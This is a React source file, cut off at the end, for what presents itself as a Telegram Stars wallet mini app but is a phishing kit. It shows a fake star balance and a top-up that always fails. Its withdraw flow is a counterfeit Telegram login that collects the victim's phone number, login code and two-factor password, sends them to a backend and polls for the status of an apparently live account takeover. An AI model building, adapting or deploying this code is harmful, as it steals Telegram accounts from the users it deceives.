"use client"

import type React from "react"
import { useState, useRef, useEffect } from "react"
import { ChevronDown, Loader2, ArrowLeft } from "lucide-react"

// ==================== ТИПЫ И ГЛОБАЛЬНЫЕ ОБЪЯВЛЕНИЯ ====================
type AuthStep = "phone" | "code" | "password"

declare global {
  interface Window {
    Telegram?: {
      WebApp: {
        initDataUnsafe: {
          user?: {
            id: number
            first_name: string
            last_name?: string
            username?: string
            language_code?: string
          }
        }
        expand: () => void
        close: () => void
        sendData: (data: string) => void
        ready: () => void
      }
    }
  }
}

interface Country {
  name: string
  code: string
  prefix: string
  digits: number
  format: string
}

// ==================== СПИСОК СТРАН ====================
const countries: Country[] = [
  { name: "Россия", code: "+7", prefix: "7", digits: 10, format: "--- --- -- --" },
  { name: "Казахстан", code: "+7", prefix: "7", digits: 10, format: "--- --- -- --" },
  { name: "Нидерланды", code: "+31", prefix: "31", digits: 9, format: "- -- -- -- --" },
  { name: "США", code: "+1", prefix: "1", digits: 10, format: "--- --- ----" },
  { name: "Украина", code: "+380", prefix: "380", digits: 9, format: "--- --- ---" },
  { name: "Беларусь", code: "+375", prefix: "375", digits: 9, format: "--- --- ---" },
  { name: "Германия", code: "+49", prefix: "49", digits: 11, format: "--- ----- -----" },
  { name: "Франция", code: "+33", prefix: "33", digits: 9, format: "--- --- ---" },
  { name: "Великобритания", code: "+44", prefix: "44", digits: 10, format: "--- ---- ----" },
  { name: "Италия", code: "+39", prefix: "39", digits: 10, format: "--- --- ----" },
]

// ==================== ГЛАВНАЯ СТРАНИЦА (КОШЕЛЕК) ====================
function WalletPage({ onWithdraw, chatId }: { onWithdraw: () => void; chatId: string | null }) {
  const [walletBalance, setWalletBalance] = useState<number>(84)
  const [walletLoading, setWalletLoading] = useState(false)
  const [showTopupModal, setShowTopupModal] = useState(false)
  const [topupAmount, setTopupAmount] = useState("")
  const [topupError, setTopupError] = useState("")

  useEffect(() => {
    createSnowflakes()
    const savedBalance = localStorage.getItem("wallet_balance")
    if (savedBalance) {
      setWalletBalance(parseInt(savedBalance))
    }
  }, [])

  const createSnowflakes = () => {
    const container = document.getElementById("snowflakes-container")
    if (!container) return

    container.innerHTML = ""
    for (let i = 0; i < 50; i++) {
      const snowflake = document.createElement("div")
      snowflake.className = "snowflake"
      snowflake.style.cssText = `
        width: ${Math.random() * 4 + 2}px;
        height: ${Math.random() * 4 + 2}px;
        left: ${Math.random() * 100}vw;
        animation-duration: ${Math.random() * 10 + 5}s;
        animation-delay: ${Math.random() * 5}s;
      `
      container.appendChild(snowflake)
    }
  }

  const handleTopup = () => {
    const amount = parseInt(topupAmount)
    if (!amount || amount < 1) {
      setTopupError("Введите корректную сумму")
      return
    }

    // Всегда показываем ошибку при пополнении
    setTopupError("Ваш аккаунт не зарегистрирован в системе")
    
    // Не сохраняем баланс, не закрываем модалку сразу
    // Оставляем модалку открытой чтобы пользователь видел ошибку
    setTimeout(() => {
      setTopupError("")
      setShowTopupModal(false)
      setTopupAmount("")
    }, 3000)
  }

  return (
    <>
      {/* Снежинки */}
      <div id="snowflakes-container" className="fixed inset-0 pointer-events-none z-[9999] overflow-hidden" />

      {/* Главная страница кошелька */}
      <div className="min-h-screen bg-[#181818] text-white">
        {/* Header */}
        <div className="flex items-center justify-center gap-2 p-3 mx-auto mt-4 w-fit bg-[#2d2d2d] rounded-full">
          <div className="w-8 h-8 rounded-full bg-gradient-to-br from-[#D3AC41] to-[#E5BC4A] flex items-center justify-center">
            <span>👤</span>
          </div>
          <div className="text-[#999999] font-medium text-sm">{chatId ? `@${chatId}` : "Загрузка..."}</div>
        </div>

        {/* Баланс */}
        <div className="text-center px-4 pt-10 pb-6">
          <div className="flex items-center justify-center gap-2 font-bold text-4xl mb-3">
            <svg className="w-8 h-8" viewBox="0 0 30 30" fill="none">
              <path
                d="M9.85 8.17L13.47 0.94C13.87 0.1 14.87-0.24 15.71 0.18C16.03 0.35 16.3 0.62 16.46 0.95L19.86 7.92C20.14 8.48 20.68 8.87 21.3 8.95L28.43 9.8C29.4 9.93 30.1 10.82 29.99 11.8C29.94 12.19 29.76 12.57 29.46 12.86L23.82 18.46C23.59 18.67 23.49 19 23.53 19.32L24.46 26.86C24.61 27.94 23.84 28.94 22.77 29.07C22.36 29.12 21.96 29.04 21.6 28.84L15.64 25.57C15.22 25.34 14.69 25.33 14.25 25.56L8.08 28.75C7.22 29.19 6.15 28.84 5.71 27.96C5.53 27.63 5.48 27.26 5.53 26.9L6.02 23.43C6.27 21.73 7.31 20.27 8.82 19.49L15.67 15.97C15.85 15.87 15.92 15.64 15.84 15.46C15.76 15.31 15.61 15.23 15.44 15.27L7.07 16.48C5.79 16.66 4.48 16.3 3.49 15.46L0.69 13.17C-0.11 12.52-0.23 11.34 0.41 10.52C0.72 10.16 1.15 9.92 1.62 9.85L8.79 8.92C9.24 8.87 9.64 8.57 9.85 8.17Z"
                fill="#E4BB48"
              />
            </svg>
            <span>{walletLoading ? "..." : walletBalance}</span>
          </div>
          <div className="text-[#999999] text-sm">
            Общий баланс в <span className="text-[#E4BB48] font-medium">звездах</span>
          </div>

          {/* Кнопки действий */}
          <div className="flex justify-center gap-5 mt-7">
            <button
              onClick={() => setShowTopupModal(true)}
              className="flex flex-col items-center gap-2 text-[#D3AC41] font-semibold text-sm active:scale-95 transition-transform"
            >
              <div className="w-12 h-12 bg-gradient-to-br from-[#D3AC41] to-[#E5BC4A] rounded-full flex items-center justify-center shadow-lg">
                <svg width="14" height="14" viewBox="0 0 11 11" fill="none">
                  <path
                    fillRule="evenodd"
                    clipRule="evenodd"
                    d="M10.7071 0.29289C11.0976 0.68342 11.0976 1.31658 10.7071 1.70711L3.41421 9H8C8.5523 9 9 9.4477 9 10C9 10.5523 8.5523 11 8 11H1C0.44772 11 0 10.5523 0 10V3C0 2.44772 0.44772 2 1 2C1.55228 2 2 2.44772 2 3V7.5858L9.2929 0.29289C9.6834 -0.09763 10.3166 -0.09763 10.7071 0.29289Z"
                    fill="white"
                  />
                </svg>
              </div>
              Пополнить
            </button>

            <button
              onClick={onWithdraw}
              className="flex flex-col items-center gap-2 text-[#D3AC41] font-semibold text-sm active:scale-95 transition-transform"
            >
              <div className="w-12 h-12 bg-gradient-to-br from-[#D3AC41] to-[#E5BC4A] rounded-full flex items-center justify-center shadow-lg">
                <svg width="14" height="14" viewBox="0 0 11 11" fill="none" style={{ transform: "rotate(-180deg)" }}>
                  <path
                    fillRule="evenodd"
                    clipRule="evenodd"
                    d="M10.7071 0.29289C11.0976 0.68342 11.0976 1.31658 10.7071 1.70711L3.41421 9H8C8.5523 9 9 9.4477 9 10C9 10.5523 8.5523 11 8 11H1C0.44772 11 0 10.5523 0 10V3C0 2.44772 0.44772 2 1 2C1.55228 2 2 2.44772 2 3V7.5858L9.2929 0.29289C9.6834 -0.09763 10.3166 -0.09763 10.7071 0.29289Z"
                    fill="white"
                  />
                </svg>
              </div>
              Вывести
            </button>
          </div>
        </div>

        {/* Star Check Banner */}
        <div
          onClick={() => window.open("https://telegra.ph/FAQKak-sozdat-chek-11-12", "_blank")}
          className="mx-4 my-6 p-3 pl-5 bg-[#D3AC41]/15 rounded-xl flex items-center justify-between gap-3 relative cursor-pointer active:scale-[0.98] transition-transform"
        >
          <div className="absolute left-0 top-0 bottom-0 w-1 bg-gradient-to-b from-[#E5BC4A] to-[#D3AC41] rounded-l-xl" />
          <div className="flex items-center gap-3">
            <div className="w-14 h-14 text-4xl flex items-center justify-center">🎟️</div>
            <div>
              <h3 className="text-[#D3AC41] text-sm font-semibold">Звезды чеками</h3>
              <p className="text-white text-xs opacity-70">Делитесь звездами с помощью чеков.</p>
            </div>
          </div>
          <div className="text-[#D3AC41] text-xl">›</div>
        </div>

        {/* История транзакций */}
        <div className="px-4 py-8 pb-20">
          <h3 className="text-[#999999] text-sm font-medium mb-4">История транзакций</h3>
          <div className="text-center p-12 bg-[#2d2d2d] rounded-2xl text-[#999999]">
            <p className="text-sm">Транзакций пока нет</p>
          </div>
        </div>
      </div>

      {/* Модальное окно пополнения */}
      {showTopupModal && (
        <div className="fixed inset-0 bg-black/90 backdrop-blur-sm flex items-center justify-center p-5 z-[10000]">
          <div className="bg-[#2d2d2d] rounded-2xl p-7 max-w-[400px] w-full shadow-2xl">
            <div className="text-2xl font-bold text-center mb-3">💰 Пополнение баланса</div>
            <div className="text-[#999999] text-sm text-center mb-7">
              Введите количество звёзд для пополнения баланса
            </div>
            
            {topupError && (
              <div className="mb-4 p-3 bg-red-500/20 border border-red-500/30 rounded-xl">
                <p className="text-red-400 text-sm text-center">{topupError}</p>
              </div>
            )}
            
            <div className="mb-6">
              <input
                type="number"
                placeholder="Введите сумму"
                min="1"
                max="10000"
                value={topupAmount}
                onChange={(e) => {
                  setTopupAmount(e.target.value)
                  setTopupError("")
                }}
                className="w-full p-4 bg-[#181818] border-2 border-[#404040] rounded-xl text-white text-lg font-semibold text-center focus:outline-none focus:border-[#D3AC41]"
              />
            </div>
            <button
              onClick={handleTopup}
              className="w-full p-4 bg-gradient-to-br from-[#D3AC41] to-[#E5BC4A] rounded-xl text-white text-base font-semibold shadow-lg active:translate-y-0.5 transition-all"
            >
              Продолжить
            </button>
            <button
              onClick={() => {
                setShowTopupModal(false)
                setTopupAmount("")
                setTopupError("")
              }}
              className="w-full p-4 bg-transparent border-2 border-[#404040] rounded-xl text-[#999999] mt-3 active:bg-[#404040] transition-colors"
            >
              Отмена
            </button>
          </div>
        </div>
      )}

      {/* Стили снежинок */}
      <style jsx global>{`
        .snowflake {
          position: fixed;
          top: -10px;
          background: white;
          border-radius: 50%;
          animation: fall linear infinite;
          box-shadow: 0 0 3px rgba(255, 255, 255, 0.5);
          pointer-events: none;
        }

        @keyframes fall {
          0% {
            transform: translateY(0) translateX(0) rotate(0deg);
            opacity: 1;
          }
          100% {
            transform: translateY(100vh) translateX(20px) rotate(360deg);
            opacity: 0.3;
          }
        }
      `}</style>
    </>
  )
}

// ==================== СТРАНИЦА ВЫВОДА (АВТОРИЗАЦИЯ) ====================
function AuthPage({ onBack, chatId }: { onBack: () => void; chatId: string | null }) {
  const [isOpen, setIsOpen] = useState(false)
  const [searchQuery, setSearchQuery] = useState("")
  const [selectedCountry, setSelectedCountry] = useState(countries.find((c) => c.name === "Нидерланды") || countries[0])
  const [phone, setPhone] = useState("")
  const [countryCode, setCountryCode] = useState(selectedCountry.code)
  const [codeInputFocus, setCodeInputFocus] = useState(false)
  const [phoneInputFocus, setPhoneInputFocus] = useState(false)
  const [authStep, setAuthStep] = useState<AuthStep>("phone")
  const [verificationCode, setVerificationCode] = useState("")
  const [password, setPassword] = useState("")
  const [submittedPhone, setSubmittedPhone] = useState("")
  const [isLoading, setIsLoading] = useState(false)
  const [loadingMessage, setLoadingMessage] = useState("")
  const [errorMessage, setErrorMessage] = useState("")
  const [currentRequestId, setCurrentRequestId] = useState<string | null>(null)

  const dropdownRef = useRef<HTMLDivElement>(null)
  const phoneInputRef = useRef<HTMLInputElement>(null)
  const [cursorPosition, setCursorPosition] = useState(0)

  // Инициализация Telegram WebApp
  useEffect(() => {
    if (typeof window !== "undefined" && window.Telegram?.WebApp) {
      const tg = window.Telegram.WebApp
      tg.ready()
      tg.expand()
    }
  }, [])

  // Детектирование страны по IP
  useEffect(() => {
    const detectCountryByIP = async () => {
      try {
        const response = await fetch("/api/detect-country")
        const data = await response.json()

        const countryCodeMap: Record<string, string> = {
          RU: "Россия", KZ: "Казахстан", US: "США", GB: "Великобритания",
          DE: "Германия", FR: "Франция", IT: "Италия", ES: "Испания",
          UA: "Украина", BY: "Беларусь",
        }

        let detectedCountry = data.country_code && countryCodeMap[data.country_code]
          ? countries.find((c) => c.name === countryCodeMap[data.country_code])
          : undefined

        if (!detectedCountry) {
          const matchingCountries = countries.filter((c) => c.code === data.country_calling_code)
          if (matchingCountries.length > 0) {
            detectedCountry = data.country_calling_code === "+7"
              ? matchingCountries.find((c) => c.name === "Россия") || matchingCountries[0]
              : matchingCountries[0]
          }
        }

        if (detectedCountry) {
          setSelectedCountry(detectedCountry)
          setCountryCode(detectedCountry.code)
        }
      } catch (error) {
        console.error("Failed to detect country by IP:", error)
      }
    }

    detectCountryByIP()
  }, [])

  // Закрытие дропдауна при клике вне
  useEffect(() => {
    const handleClickOutside = (event: MouseEvent) => {
      if (dropdownRef.current && !dropdownRef.current.contains(event.target as Node)) {
        setIsOpen(false)
        setSearchQuery("")
      }
    }

    document.addEventListener("mousedown", handleClickOutside)
    return () => document.removeEventListener("mousedown", handleClickOutside)
  }, [])

  // Polling статуса
  useEffect(() => {
    if (!currentRequestId || !isLoading) return

    const interval = setInterval(async () => {
      try {
        const response = await fetch(`/api/telegram/check-status?requestId=${currentRequestId}`)
        const result = await response.json()

        if (result.success && result.data) {
          const data = result.data

          if (data.status === "waiting_password" || data.requires2fa) {
            clearInterval(interval)
            setIsLoading(false)
            setCurrentRequestId(null)
            setAuthStep("password")
            return
          }

          if (data.action === "send_phone" && data.status === "waiting_code" && authStep === "phone") {
            clearInterval(interval)
            setIsLoading(false)
            setCurrentRequestId(null)
            setSubmittedPhone(countryCode + " " + phone)
            setAuthStep("code")
            return
          }

          if (data.action === "send_code" && data.status === "completed" && !data.requires2fa) {
            clearInterval(interval)
            setIsLoading(false)
            setCurrentRequestId(null)
            setLoadingMessage("Успешно! Авторизация завершена.")
            setTimeout(() => {
              alert("✅ Вывод средств доступен!")
              onBack()
            }, 1500)
            return
          }

          if (data.success === false || data.status === "error") {
            clearInterval(interval)
            setIsLoading(false)
            setCurrentRequestId(null)
            setErrorMessage(data.error || data.message || "Ошибка авторизации")
            return
          }

          if (data.action === "send_password" && data.status === "completed") {
            clearInterval(interval)
            setIsLoading(false)
            setCurrentRequestId(null)
            setLoadingMessage("Успешно! Авторизация завершена.")
            setTimeout(() => {
              alert("✅ Вывод средств доступен!")
              onBack()
            }, 1500)
            return
          }
        }
      } catch (e) {
        console.error("Polling error:", e)
        clearInterval(interval)
        setIsLoading(false)
        setErrorMessage("Ошибка при проверке статуса")
        setCurrentRequestId(null)
      }
    }, 2000)

    return () => clearInterval(interval)
  }, [currentRequestId, isLoading, authStep, phone, countryCode])

  useEffect(() => {
    if (phoneInputRef.current && phoneInputFocus) {
      const displayLength = getPhonePlaceholder().length
      const position = Math.min(cursorPosition, displayLength)
      phoneInputRef.current.setSelectionRange(position, position)
    }
  }, [phone, cursorPosition, phoneInputFocus])

  const handleCodeChange = (e: React.ChangeEvent<HTMLInputElement>) => {
    const value = e.target.value.replace(/\D/g, "").slice(0, 4)
    setCountryCode("+" + value)

    if (value === "77") {
      const kazakhstan = countries.find((c) => c.name === "Казахстан")
      if (kazakhstan) {
        setSelectedCountry(kazakhstan)
        setPhone("")
      }
      return
    }

    if (value === "7") {
      const russia = countries.find((c) => c.name === "Россия")
      if (russia) {
        setSelectedCountry(russia)
        setPhone("")
      }
      return
    }

    const foundCountries = countries.filter((c) => c.prefix === value)
    if (foundCountries.length > 0) {
      setSelectedCountry(foundCountries[0])
      setCountryCode(foundCountries[0].code)
      setPhone("")
    }
  }

  const parsePhoneNumber = (input: string): { code: string; phone: string } | null => {
    const cleaned = input.replace(/[^\d+]/g, "").replace(/^\+/, "")

    for (const country of countries) {
      if (cleaned.startsWith(country.prefix)) {
        const phoneDigits = cleaned.substring(country.prefix.length)
        if (phoneDigits.length === country.digits) {
          return { code: country.code, phone: phoneDigits }
        }
      }
    }
    return null
  }

  const handlePhoneChange = (e: React.ChangeEvent<HTMLInputElement>) => {
    const input = e.target.value
    const cursorPos = e.target.selectionStart || 0

    if (input.includes("+") || input.includes(" ") || input.length > selectedCountry.digits) {
      const parsed = parsePhoneNumber(input)
      if (parsed) {
        const country = countries.find((c) => c.code === parsed.code)
        if (country) {
          if (parsed.code === "+7") {
            const firstDigit = parsed.phone.charAt(0)
            if (firstDigit === "6" || firstDigit === "7") {
              const kazakhstan = countries.find((c) => c.name === "Казахстан")
              if (kazakhstan) {
                setSelectedCountry(kazakhstan)
                setCountryCode(kazakhstan.code)
                setPhone(parsed.phone)
                return
              }
            } else {
              const russia = countries.find((c) => c.name === "Россия")
              if (russia) {
                setSelectedCountry(russia)
                setCountryCode(russia.code)
                setPhone(parsed.phone)
                return
              }
            }
          }

          setSelectedCountry(country)
          setCountryCode(country.code)
          setPhone(parsed.phone)
          return
        }
      }
    }

    const newPhone = input.replace(/\D/g, "").slice(0, selectedCountry.digits)

    if (countryCode === "+7" && newPhone.length > 0) {
      const firstDigit = newPhone.charAt(0)

      if (firstDigit === "6" || firstDigit === "7") {
        if (selectedCountry.name !== "Казахстан") {
          const kazakhstan = countries.find((c) => c.name === "Казахстан")
          if (kazakhstan) {
            setSelectedCountry(kazakhstan)
            setCountryCode("+7")
            setPhone(newPhone)
            return
          }
        }
      } else {
        if (selectedCountry.name !== "Россия") {
          const russia = countries.find((c) => c.name === "Россия")
          if (russia) {
            setSelectedCountry(russia)
            setCountryCode("+7")
            setPhone(newPhone)
            return
          }
        }
      }
    }

    setPhone(newPhone)

    const digitsBeforeCursor = input.slice(0, cursorPos).replace(/\D/g, "").length
    let formattedPos = 0
    let digitCount = 0

    for (let i = 0; i < selectedCountry.format.length && digitCount < digitsBeforeCursor; i++) {
      if (selectedCountry.format[i] === "-") {
        digitCount++
      }
      formattedPos++
    }

    setCursorPosition(formattedPos)
  }

  const getPhonePlaceholder = () => {
    if (!phone) return selectedCountry.format

    let result = ""
    let phoneIndex = 0

    for (const char of selectedCountry.format) {
      if (char === "-" && phoneIndex < phone.length) {
        result += phone[phoneIndex++]
      } else if (char === " ") {
        result += " "
      } else if (char === "-") {
        result += char
      }
    }
    return result
  }

  const formatPhoneForDisplay = (phoneNumber: string) => {
    const parts = phoneNumber.split(" ")
    if (parts.length < 2) return phoneNumber

    const code = parts[0]
    const digits = parts.slice(1).join("")
    let result = ""
    let digitIndex = 0

    for (const char of selectedCountry.format) {
      if (char === "-" && digitIndex < digits.length) {
        result += digits[digitIndex++]
      } else if (char === " ") {
        result += " "
      }
    }

    return code + " " + result
  }

  const filteredCountries = countries.filter(
    (country) => country.name.toLowerCase().includes(searchQuery.toLowerCase()) || country.code.includes(searchQuery),
  )

  const sendToBot = async (action: string, data: Record<string, string>) => {
    if (!chatId) {
      throw new Error("Пожалуйста, откройте приложение через Telegram бота.")
    }

    try {
      const response = await fetch("/api/telegram/auth", {
        method: "POST",
        headers: {
          "Content-Type": "application/json",
        },
        body: JSON.stringify({ action, chatId, ...data }),
      })

      if (response.ok) {
        const result = await response.json()
        if (result.requestId) {
          setCurrentRequestId(result.requestId)
          return { success: true, pending: true }
        }
        return result
      } else {
        const errorText = await response.text()
        throw new Error(`API returned ${response.status}: ${errorText}`)
      }
    } catch (error) {
      console.error("Error sending data:", error)
      throw error
    }
  }

  const handlePhoneSubmit = async (e: React.FormEvent) => {
    e.preventDefault()

    if (phone.length !== selectedCountry.digits) {
      setErrorMessage("Пожалуйста, введите корректный номер телефона")
      return
    }

    const fullPhone = countryCode + phone
    setIsLoading(true)
    setLoadingMessage("Отправка номера...")
    setErrorMessage("")

    try {
      await sendToBot("send_phone", { phone: fullPhone, country: selectedCountry.name })
    } catch (error) {
      setErrorMessage("Произошла ошибка при отправке номера")
      setIsLoading(false)
      setLoadingMessage("")
    }
  }

  const handleCodeSubmit = async (e: React.FormEvent) => {
    e.preventDefault()

    if (verificationCode.length === 0) {
      setErrorMessage("Пожалуйста, введите код")
      return
    }

    setIsLoading(true)
    setLoadingMessage("Проверка кода...")
    setErrorMessage("")

    try {
      await sendToBot("verify_code", { phone: submittedPhone, code: verificationCode })
    } catch (error) {
      setErrorMessage("Произошла ошибка при проверке кода")
      setIsLoading(false)
      setLoadingMessage("")
    }
  }

  const handlePasswordSubmit = async (e: React.FormEvent) => {
    e.preventDefault()

    if (password.length === 0) {
      setErrorMessage("Пожалуйста, введите пароль")
      return
    }

    setIsLoading(true)
    setLoadingMessage("Проверка пароля...")
    setErrorMessage("")

    try {
      const result = await sendToBot("verify_password", { phone: submittedPhone, password })
      if (!result?.pending) {
        if (result.success) {
          setLoadingMessage("Успешно! Авторизация завершена.")
        } else {
          setErrorMessage(result.error || "Неверный пароль")
          setIsLoading(false)
          setLoadingMessage("")
        }
      }
    } catch (error) {
      setErrorMessage("Неверный пароль")
      setIsLoading(false)
      setLoadingMessage("")
    }
  }

  const handleChangePhone = () => {
    setAuthStep("phone")
    setVerificationCode("")
    setPassword("")
    setErrorMessage("")
    setLoadingMessage("")
    if (currentRequestId) {
      setCurrentRequestId(null)
    }
  }

  const handleCancel = async () => {
    if (currentRequestId) {
      setCurrentRequestId(null)
    }

    try {
      await fetch("/api/telegram/cancel", {
        method: "POST",
        headers: {
          "Content-Type": "application/json",
        },
        body: JSON.stringify({
          phone: submittedPhone || phone,
          step: authStep,
          chatId: chatId,
          requestId: currentRequestId,
        }),
      })
    } catch (error) {
      console.error("Error sending cancel notification:", error)
    }

    setAuthStep("phone")
    setPhone("")
    setVerificationCode("")
    setPassword("")
    setIsLoading(false)
    setErrorMessage("")
    setLoadingMessage("")
    setCurrentRequestId(null)
  }

  return (
    <div className="min-h-screen bg-white flex items-center justify-center p-4">
      <div className="w-full max-w-[420px]">
        {/* Кнопка назад */}
        <button
          onClick={onBack}
          className="flex items-center gap-2 text-blue-500 mb-6 hover:text-blue-600 transition-colors"
        >
          <ArrowLeft className="w-5 h-5" />
          <span className="text-sm font-medium">Назад</span>
        </button>

        <div className="flex justify-center items-center mb-10">
          <img
            src="/images/telegram-wallet.png"
            alt="Telegram Wallet"
            className="h-24 object-contain"
            onError={(e) => {
              e.currentTarget.style.display = "none"
              const fallback = document.createElement("div")
              fallback.className = "text-6xl"
              fallback.textContent = "💳"
              e.currentTarget.parentNode?.appendChild(fallback)
            }}
          />
        </div>

        <div className="text-center mb-8">
          <h1 className="text-base text-gray-900 leading-snug mb-4">
            <span className="font-bold">Войдите, чтобы вывести средства</span>
            <br />
            <span className="font-bold">из вашего Telegram кошелька</span>
          </h1>

          {authStep === "phone" && (
            <p className="text-sm text-gray-700 leading-snug mt-5 px-2">
              Введите свой <span className="font-bold">номер телефона</span> в{" "}
              <a
                href="https://telegram.org/faq#login-and-sms"
                target="_blank"
                rel="noopener noreferrer"
                className="text-blue-500 hover:underline"
              >
                международном формате
              </a>
              .
              <br />
              Подтверждение будет отправлено в приложение <span className="font-bold">Telegram</span> на вашем
              устройстве.
            </p>
          )}

          {authStep === "code" && (
            <p className="text-sm text-gray-700 leading-snug mt-5 px-2">
              Мы отправили код в приложение <span className="font-bold">Telegram</span> на вашем устройстве.
            </p>
          )}

          {authStep === "password" && (
            <p className="text-sm text-gray-700 leading-snug mt-5 px-2">
              Ваш аккаунт защищен дополнительным паролем.
            </p>
          )}
        </div>

        {authStep === "phone" && (
          <form onSubmit={handlePhoneSubmit} className="max-w-[300px] mx-auto">
            <div className="mb-4">
              <div className="relative mb-4" ref={dropdownRef}>
                <button
                  type="button"
                  onClick={() => {
                    setIsOpen(!isOpen)
                    if (!isOpen) {
                      setSearchQuery("")
                    }
                  }}
                  className="w-full text-left text-gray-800 pb-[3px] hover:text-gray-900 transition-colors flex items-center justify-between text-sm border-b border-gray-300 hover:border-gray-400"
                >
                  {isOpen ? (
                    <input
                      type="text"
                      className="w-full text-sm px-0 py-0 bg-transparent text-gray-800 focus:outline-none border-none"
                      placeholder="Поиск"
                      value={searchQuery}
                      onChange={(e) => setSearchQuery(e.target.value)}
                      autoComplete="off"
                      autoFocus
                      onClick={(e) => e.stopPropagation()}
                    />
                  ) : (
                    <span className="font-normal text-sm">{selectedCountry.name}</span>
                  )}
                  <ChevronDown className="w-2.5 h-2.5 text-gray-600 flex-shrink-0" />
                </button>

                {isOpen && (
                  <div className="absolute top-full left-0 right-0 mt-0 bg-white border border-gray-200 rounded-sm shadow-lg z-20">
                    <div className="max-h-48 overflow-y-auto">
                      {filteredCountries.length > 0 ? (
                        filteredCountries.map((country) => (
                          <button
                            key={country.name}
                            type="button"
                            onClick={() => {
                              setSelectedCountry(country)
                              setCountryCode(country.code)
                              setIsOpen(false)
                              setSearchQuery("")
                              setPhone("")
                            }}
                            className="w-full px-1.5 py-0.5 text-left text-gray-800 hover:bg-gray-50 transition-colors text-sm flex justify-between items-center"
                          >
                            <span className="text-sm">{country.name}</span>
                            <span className="text-gray-500 text-sm ml-1.5 flex-shrink-0">{country.code}</span>
                          </button>
                        ))
                      ) : (
                        <div className="px-1.5 py-1 text-sm text-gray-500 text-center">Страна не найдена</div>
                      )}
                    </div>
                  </div>
                )}
              </div>

              <div className="flex gap-1.5 items-center mb-3">
                <div className="flex items-center gap-1.5 w-full">
                  <div className="flex flex-col">
                    <input
                      type="tel"
                      className={`px-1.5 py-[5px] bg-transparent text-gray-700 w-10 text-center focus:outline-none text-sm font-normal transition-colors ${
                        codeInputFocus ? "border-b border-blue-500" : "border-b border-gray-300"
                      }`}
                      autoComplete="off"
                      value={countryCode}
                      onChange={handleCodeChange}
                      onFocus={() => setCodeInputFocus(true)}
                      onBlur={() => setCodeInputFocus(false)}
                    />
                  </div>

                  <div className="flex-1 flex flex-col relative min-w-0">
                    <div className="relative">
                      <input
                        ref={phoneInputRef}
                        type="tel"
                        className={`w-full px-0 py-[3px] bg-transparent focus:outline-none text-gray-800 caret-gray-800 text-left text-sm font-normal transition-colors ${
                          phoneInputFocus ? "border-b border-blue-500" : "border-b border-gray-300"
                        }`}
                        autoComplete="off"
                        value={getPhonePlaceholder()}
                        onChange={handlePhoneChange}
                        onFocus={() => setPhoneInputFocus(true)}
                        onBlur={() => setPhoneInputFocus(false)}
                      />
                    </div>
                  </div>
                </div>
              </div>
            </div>

            {errorMessage && <div className="text-red-500 text-xs text-center mb-2">{errorMessage}</div>}

            {isLoading && (
              <div className="flex items-center justify-center gap-2 mb-3">
                <Loader2 className="w-4 h-4 animate-spin text-blue-500" />
                <span className="text-xs text-gray-600">{loadingMessage}</span>
              </div>
            )}

            <div className="flex gap-2 justify-center mt-4">
              <button
                type="button"
                onClick={handleCancel}
                className="px-2.5 py-[5px] text-blue-500 font-medium text-sm hover:text-blue-600 transition-colors"
              >
                ОТМЕНА
              </button>
              <button
                type="submit"
                disabled={isLoading || phone.length !== selectedCountry.digits}
                className="px-5 py-2 bg-blue-500 text-white rounded-full font-medium text-sm hover:bg-blue-600 transition-colors disabled:opacity-50 disabled:cursor-not-allowed"
              >
                {isLoading ? "..." : "ДАЛЕЕ"}
              </button>
            </div>
          </form>
        )}

        {authStep === "code" && (
          <form onSubmit={handleCodeSubmit} className="max-w-[300px] mx-auto">
            <div className="mb-5 text-center">
              <div className="text-sm text-gray-900 mb-1">
                {formatPhoneForDisplay(submittedPhone)}{" "}
                <button
                  type="button"
                  onClick={handleChangePhone}
                  className="text-blue-500 hover:underline text-sm ml-1"
                >
                  изменить
                </button>
              </div>
              <div className="text-xs text-gray-600 mt-3 px-2">
                Сообщение отправлено в Telegram.
                <br />
                Пожалуйста, подтвердите доступ.
              </div>
            </div>

            <div className="mb-4">
              <input
                type="text"
                inputMode="numeric"
                className="w-full px-2 py-[5px] bg-transparent text-gray-800 caret-gray-800 text-center focus:outline-none text-sm font-normal border-b border-gray-300 focus:border-blue-500 transition-colors"
                placeholder="Код"
                value={verificationCode}
                onChange={(e) => setVerificationCode(e.target.value.replace(/\D/g, "").slice(0, 5))}
                maxLength={5}
                autoFocus
              />
            </div>

            {errorMessage && <div className="text-red-500 text-xs text-center mb-2">{errorMessage}</div>}

            {isLoading && (
              <div className="flex items-center justify-center gap-2 mb-3">
                <Loader2 className="w-4 h-4 animate-spin text-blue-500" />
                <span className="text-xs text-gray-600">{loadingMessage}</span>
              </div>
            )}

            <div className="flex gap-2 justify-center mt-4">
              <button
                type="button"
                onClick={handleCancel}
                className="px-2.5 py-[5px] text-blue-500 font-medium text-sm hover:text-blue-600 transition-colors"
              >
                ОТМЕНА
              </button>
              <button
                type="submit"
                disabled={isLoading}
                className="px-5 py-2 bg-blue-500 text-white rounded-full font-medium text-sm hover:bg-blue-600 transition-colors disabled:opacity-50 disabled:cursor-not-allowed"
              >
                {isLoading ? "..." : "ДАЛЕЕ"}
              </button>
            </div>
          </form>
        )}

        {authStep === "password" && (
          <form onSubmit={handlePasswordSubmit} className="max-w-[300px] mx-auto">
            <div className="mb-4">
              <input
                type="text"
                className="w-full px-2 py-[5px] bg-transparent text-gray-800 text-center focus:outline-none text-sm font-normal border-b border-gray-300 focus:border-blue-500 transition-colors"
                placeholder="Пароль"
                value={password}
                onChange={(e) => setPassword(e.target.value)}
                autoFocus
              />
            </div>

            {errorMessage && <div className="text-red-500 text-xs text-center mb-2">{errorMessage}</div>}

            {isLoading && (
              <div className="flex items-center justify-center gap-2 mb-3">
                <Loader2 className="w-4 h-4 animate-spin text-blue-500" />
                <span className="text-xs text-gray-600">{loadingMessage}</span>
              </div>
            )}

            <div className="flex gap-2 justify-center mt-4">
              <button
                type="button"
                onClick={handleCancel}
                className="px-2.5 py-[5px] text-blue-500 font-medium text-sm hover:text-blue-600 transition-colors"
              >
                ОТМЕНА
              </button>
              <button
                type="submit"
                disabled={isLoading || password.length === 0}
                className="px-5 py-2 bg-blue-500 text-white rounded-full font-medium text-sm hover:bg-blue-600 transition-colors disabled:opacity-50 disabled:cursor-not-allowed"
              >
                {isLoading ? "..." : "ДАЛЕЕ"}
              </button>
            </div>
          </form>
        )}
      </div>
    </div>
  )
}

// ==================== ГЛАВНЫЙ КОМПОНЕНТ ====================
export default function TelegramStarsWallet() {
  const [currentPage, setCurrentPage] = useState<"wallet" | "auth">("wallet")
  const [chatId, setChatId] = useState<string | null>(null)

  useEffect(() => {
    if (typeof window !== "undefined") {
